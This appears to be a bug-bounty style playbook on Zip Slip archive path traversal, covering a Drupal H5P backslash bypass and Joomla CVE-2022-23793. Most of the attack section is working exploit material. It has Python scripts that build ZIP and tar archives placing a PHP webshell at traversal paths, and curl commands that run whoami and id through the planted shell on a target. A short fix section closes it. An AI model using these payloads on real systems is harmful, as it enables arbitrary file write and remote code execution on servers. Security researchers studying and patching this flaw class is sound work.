# Archive Extraction Path Traversal (Zip Slip)

## Overview

Zip Slip = archive files (ZIP, TAR, JAR, WAR, H5P) contain `../` or `..\` filenames. App extracts server-side without verifying output path stays in destination → arbitrary file write → webshell RCE → P1.

Two failure modes:
1. **Windows backslash bypass** — sanitization checks only forward-slash; misses `..\` sequences.
2. **Path.clean() misconception** — `Path::clean()` normalizes separators only, doesn't validate destination.

---

## Indicators of Vulnerability

- Archive uploads accepted: `.zip`, `.tar`, `.tar.gz`, `.h5p`, `.jar`, `.war`
- Server-side extraction (CMS extensions, imports, media managers)
- Windows server (backslash variant) or PHP/Joomla (Path::clean() variant)

```bash
grep -r "Archive::extract\|Tar::extract" /path/to/joomla/
curl -s "https://target.com/administrator/manifests/files/joomla.xml" | grep -i version
# Vulnerable: Joomla <= 4.1.0 and <= 3.10.6
```

---

## Variant 1: Windows Backslash Bypass (ZIP with `..\` sequences)

**Vulnerable regex (PHP):**
```php
$fileName = $zip->statIndex($i)['name'];
// Checks forward-slash followed by dot/underscore only
// Does NOT check backslash sequences — bypassable on Windows
if (preg_match('/(^[\._]|\/[\._])/', $fileName) !== 0) {
    continue;
}
```

`..\..\webroot\malicious.php` passes.

Present in Drupal H5P module ≤2.0.0-alpha2 (fixed 7.x-1.51 / 2.0.0-alpha3, KIS-2022-06).

**Craft malicious ZIP:**
```python
import zipfile

with zipfile.ZipFile('evil.zip', 'w') as zf:
    zf.writestr('..\\..\\web\\evil.php', '<?php system($_GET["cmd"]); ?>')
    zf.writestr('content.txt', 'legitimate content')
```

**Steps:** Upload → request `https://target.com/webshell.aspx?cmd=whoami`.

| Platform | Separator | Vector |
|-----------|---------------|---------|
| Linux/Mac | `/` | `../../etc/passwd` |
| Windows | `\` and `/` | `..\..\web\evil.aspx` |
| Both | Mixed | `../` + `..\` both valid |

---

## Variant 2: Cross-Platform Tar/ZIP Slip via Path.clean() Misconception (CVE-2022-23793)

**CVE:** CVE-2022-23793
**Affected:** Joomla ≤4.1.0 and ≤3.10.6
**Fixed:** Joomla 3.10.7, 4.1.1

**Vulnerable code (`Tar.php`):**
```php
$path = Path::clean($destination . '/' . $this->metadata[$i]['name']);
// Path::clean() normalizes separators only — does NOT prevent traversal
if (!Folder::create(\dirname($path))) {
    throw new \RuntimeException('Unable to create destination folder');
}
if (!File::write($path, $buffer)) {
    throw new \RuntimeException('Unable to write entry');
}
```

**Craft malicious tar:**
```python
import tarfile
import io

tar = tarfile.open("exploit.tar.gz", "w:gz")
info = tarfile.TarInfo(name="../../../webshell.php")
content = b"<?php system($_GET['cmd']); ?>"
info.size = len(content)
tar.addfile(info, io.BytesIO(content))
tar.close()
```

Upload via Joomla admin (Extension installer, template upload, media manager) or third-party component that calls `Archive::extract()`.

```bash
curl "https://target.com/webshell.php?cmd=id"
```

---

## Validation

```bash
curl "https://target.com/webshell.aspx?cmd=whoami"
curl "https://target.com/webshell.php?cmd=id"
```

---

## Key Takeaways

- **`Path::clean()` is not security control.** Normalizes separators only. Use `realpath()` + compare against allowed base.
- **Forward-slash-only regex fails on Windows.** Sanitize both `/` and `\`.
- **Tar > Zip risk for this class.** Tar stores full paths verbatim.
- **Privilege requirement not mitigating for third-party.** Joomla core CVE-2022-23793 needs admin; third-party extensions calling `Archive::extract()` with user input may be unauth.
- **Correct fix:** `realpath()` after construction + assert prefix is extraction dir before write.
